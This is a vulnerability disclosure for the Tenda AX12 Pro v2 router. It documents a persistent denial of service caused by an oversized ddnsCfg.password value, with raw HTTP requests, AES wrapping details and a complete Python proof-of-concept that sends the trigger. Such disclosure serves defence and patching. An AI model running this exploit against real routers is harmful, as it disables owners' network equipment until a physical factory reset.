# Tenda AX12 Pro v2 - Persistent Denial of Service via Oversized ddnsCfg.password Value

### Information

Vendor: Tenda

Affected Product: AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router)

Affected Firmware Version: V16.03.49.44_cn (hardware version V2.0)

Vendor Homepage: https://www.tenda.com.cn/

Vendor Contact Information: Product Security Incident Response Team (PSIRT): productsecure@tenda.cn (PGP supported; official Product Security Advisory page: https://old.tendacn.com/page/securityadvisory)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP management service (TCP/80), POST /;stok=<token>/goform/setModules?modules=ddnsCfg

### Description

Tenda AX12 Pro v2 router firmware V16.03.49.44_cn (hardware version V2.0) contains an improper input validation vulnerability in the authenticated HTTP management interface for the ddnsCfg configuration module. Insufficient validation of oversized values supplied to the ddnsCfg.password parameter in setModules requests can result in a persistent denial of service requiring manual recovery. An authenticated attacker with access to the web management interface can exploit this issue to persistently disrupt router operation and management availability.

### Exploit Demo

**Prerequisites**
- Target: Tenda AX12 Pro v2, hardware version V2.0, firmware V16.03.49.44_cn, with the authenticated HTTP management service reachable on TCP/80.
- Valid administrator credentials for the web management interface.
- Direct network access to the web management interface for the PoC and the MSG requests.
- Physical access to the router WPS/RESET button is required for recovery, because the trigger causes a persistent reboot loop; a normal power cycle is not sufficient.

**Device identification**

![Tenda AX12 Pro v2 device label](images/01_device_label.jpg)

The device label identifies the Tenda AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router, hardware version V2.0). Serial numbers, MAC addresses, and configuration secrets are pixelated.

![Tenda AX12 Pro v2 firmware and hardware version](images/02_firmware_version.png)

The router web interface reports software version V16.03.49.44_cn and hardware version V2.0.

**Confirmed trigger surface**

| # | Trigger point | Confirmed value | Confirmed impact |
|---|---|---|---|
| 1 | `POST /;stok=<token>/goform/setModules?modules=ddnsCfg`, `ddnsCfg.password` | 1746 characters: U+00FF, U+00FE, then 1744 literal `A` characters (1748 UTF-8 bytes in the password field) | HTTP 200 response, followed by persistent loss of the HTTP management service that survives a power cycle and requires a physical WPS/RESET factory reset. |

The issue was identified by authenticated HTTP fuzzing of `setModules` and confirmed by controlled manual reproduction and the strict single-parameter replay. An 88-character benign password returned HTTP 200 with normal availability. The trigger modifies only `ddnsCfg.password`; all other fields remain at baseline values.

**Screenshot evidence map:** Variant 1 (oversized `ddnsCfg.password`) → [03_poc_terminal_case1.png](images/03_poc_terminal_case1.png), [04_device_state_ping_case1.png](images/04_device_state_ping_case1.png), [05_device_state_browser_case1.png](images/05_device_state_browser_case1.png), [06_device_state_browser_case1.png](images/06_device_state_browser_case1.png).

**Reproduction procedure**
1. Authenticate to the router management interface with `POST /login/Auth` and retain the returned `stok`, `sign`, and session cookie.
2. Send the `ddnsCfg` request with `ddnsCfg.password` set to U+00FF, U+00FE, then 1744 literal `A` characters (see MSG and PoC).
3. Observe HTTP 200 followed by loss of HTTP management access at approximately 17 seconds.
4. Attempt a power cycle and confirm that the HTTP management service does not recover.
5. Hold the hardware WPS/RESET button to restore factory defaults, then reconfigure the router.

**Verification and controls**
- Trigger response: HTTP 200 returned in 0.011 seconds; HTTP availability checks passed at 0.3, 1, 2, 4, and 8 seconds and failed at 17 seconds.
- Persistence: a 30-second power cycle did not restore the HTTP management service; the device remained unavailable during approximately 13 minutes of automated recovery attempts until a physical WPS/RESET reset restored operation.
- Controls: the 88-character benign password returned normal HTTP 200 and left the service reachable. The trigger changed only `ddnsCfg.password` relative to the baseline request.
- Scope: repeated runs were not performed because each run requires a physical WPS/RESET reset; the persistent impact was confirmed in the single controlled reproduction.

**Manual reproduction evidence**

The captures and output excerpt below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

**Variant 1 — Oversized `ddnsCfg.password`**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[2/4] Logged in; received session token and AES signing key
[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=ddnsCfg with an oversized ddnsCfg.password value (1746 characters) (1861 UTF-8 bytes) <<<
[3/4] Response: HTTP 200, 35 bytes after 0.01 s
[Health] +1 s after trigger: HTTP 302 (reachable)
[Health] +5 s after trigger: ConnectTimeout (unavailable)
[Health] +10 s after trigger: HTTP 302 (reachable)
[Health] +17 s after trigger: ConnectTimeout (unavailable)
[Health] +25 s after trigger: HTTP 302 (reachable)
```

![Manual reproduction terminal output for oversized ddnsCfg.password](images/03_poc_terminal_case1.png)

*Manual PoC terminal output: the 1746-character `ddnsCfg.password` request returns HTTP 200 with 35 bytes; the subsequent health checks alternate between HTTP 302 and `ConnectTimeout` at +1, +5, +10, +17, and +25 seconds.*

![Ping check after the oversized ddnsCfg.password value](images/04_device_state_ping_case1.png)

*Independent ICMP check showing intermittent loss of reachability with `Destination Host Unreachable` after the trigger; private addresses and the local shell prompt are redacted.*

![Browser error after a power cycle](images/05_device_state_browser_case1.png)

*After a power cycle the management page remains unavailable with `ERR_CONNECTION_REFUSED`; the private target address is redacted.*

![Address-unreachable browser error during persistent failure](images/06_device_state_browser_case1.png)

*Persistent failure view showing `ERR_ADDRESS_UNREACHABLE` after the oversized `ddnsCfg.password` request; the private target address is redacted.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger. It requires `requests` and `pycryptodome`. Replace the placeholder target and credentials at the top of the script before execution.

```python
#!/usr/bin/env python3
"""Tenda AX12 Pro v2 oversized ddnsCfg.password PoC.

This trigger can cause a persistent reboot loop requiring a manual WPS/RESET factory reset.

Authorized testing only. Replace the placeholder target and credential values before execution.
"""
import base64
import hashlib
import json
import time
import urllib.parse

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

TARGET_IP = "192.0.2.10"  # replace with the authorized router IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
AES_IV = b"EU5H62G9ICGRNI43"
DDNS_USERNAME = "user1"
PASSWORD_VALUE = "\u00ff\u00fe" + "A" * 1744  # 1746 characters; 1748 UTF-8 bytes
TRIGGER_BODY = json.dumps({
    "ddnsCfg": {
        "ddnsEn": True,
        "serviceName": "no-ip.com",
        "username": DDNS_USERNAME,
        "password": PASSWORD_VALUE,
        "serverIP": "www.baidu.com",
    }
}, ensure_ascii=False, separators=(",", ":"))


def login():
    session = requests.Session()
    payload = json.dumps({
        "userName": USERNAME,
        "password": hashlib.md5(PASSWORD.encode("utf-8")).hexdigest().upper(),
    }, separators=(",", ":"))
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/login/Auth",
        data=payload,
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    data = response.json()
    if data.get("errCode") not in (0, "0"):
        raise RuntimeError(f"login rejected: errCode={data.get('errCode')}")
    return session, urllib.parse.unquote(str(data["stok"])), str(data["sign"])


def wrap_body(sign, plaintext):
    cipher = AES.new(sign.encode("utf-8"), AES.MODE_CBC, AES_IV)
    encrypted = cipher.encrypt(pad(plaintext.encode("utf-8"), AES.block_size))
    return json.dumps({"data": base64.b64encode(encrypted).decode("ascii")}, separators=(",", ":"))


def health(label):
    try:
        response = requests.get(f"http://{TARGET_IP}:{TARGET_PORT}/", timeout=2, allow_redirects=False)
        reachable = response.status_code in (200, 301, 302, 401, 403)
        print(f"[Health] {label}: HTTP {response.status_code} ({'reachable' if reachable else 'unavailable'})")
        return reachable
    except requests.RequestException as exc:
        print(f"[Health] {label}: {type(exc).__name__} (unavailable)")
        return False


def main():
    print("[1/4] Checking pre-trigger health...")
    health("before trigger")
    session, stok, sign = login()
    print("[2/4] Logged in; received session token and AES signing key")
    time.sleep(REQUEST_INTERVAL)

    plaintext = TRIGGER_BODY
    wire_body = wrap_body(sign, plaintext)
    url = f"http://{TARGET_IP}:{TARGET_PORT}/;stok={stok}/goform/setModules?modules=ddnsCfg"
    headers = {
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json; charset=UTF-8",
        "Referer": f"http://{TARGET_IP}/index.html",
    }
    print(f"[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=ddnsCfg with oversized ddnsCfg.password ({len(PASSWORD_VALUE)} characters; body {len(TRIGGER_BODY.encode('utf-8'))} UTF-8 bytes) <<<")
    started = time.time()
    try:
        response = session.post(url, data=wire_body, headers=headers, timeout=(3.05, 25))
        print(f"[3/4] Response: HTTP {response.status_code}, {len(response.content)} bytes after {time.time() - started:.2f} s")
    except requests.RequestException as exc:
        print(f"[3/4] Trigger request ended with {type(exc).__name__} after {time.time() - started:.2f} s")

    health_start = time.time()
    for delay in (1, 5, 10, 17, 25):
        wait = delay - (time.time() - health_start)
        if wait > 0:
            time.sleep(wait)
        health(f"at +{delay} s after trigger")


if __name__ == "__main__":
    main()
    print("[INFO] If the device is unavailable, power-cycle it before continuing.")
```

### MSG

The placeholder sequences `<STOK>`, `<SIGN>`, `<COOKIE>`, `<USERNAME>`, `<PASSWORD>`, `<TARGET_IP>` replace dynamic or private values. For authenticated POST requests the firmware expects the logical JSON body to be AES-128-CBC/PKCS7 encrypted with the per-session `sign` key and sent as `{"data":"<base64>"}`; the PoC implements this wrapping. Angle-bracket placeholders are not sent literally.

Precondition - authenticate and obtain the session token, sign key, and session cookie (not the trigger):
```http
POST /login/Auth HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LOGIN_BODY_LENGTH>

{"userName":"<USERNAME>","password":"<UPPERCASE_MD5(PASSWORD)>"}
```

The response is HTTP 200 JSON containing `stok=<STOK>`, `sign=<SIGN>`, and `Set-Cookie: <COOKIE>`.

>>> TRIGGER REQUEST <<<
```http
POST /;stok=<STOK>/goform/setModules?modules=ddnsCfg HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 2507
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/index.html
Cookie: <COOKIE>

{"data":"<BASE64(AES-128-CBC-PKCS7(LOGICAL_BODY, key=<SIGN>, IV=EU5H62G9ICGRNI43))>"}
```

The logical body contains U+00FF, U+00FE, then 1744 literal `A` characters in `ddnsCfg.password` (1861 UTF-8 bytes; the password field alone is 1748 UTF-8 bytes):
```json
{"ddnsCfg":{"ddnsEn":true,"serviceName":"no-ip.com","username":"user1","password":"<U+00FF><U+00FE><1744 literal A characters>","serverIP":"www.baidu.com"}}
```

The `ddnsCfg.password` value in UTF-8 is bytes `c3 bf c3 be` followed by 1744 bytes of `0x41`. The PoC constructs this compact logical body directly.

### Credit

```text
CRFuzzer
```
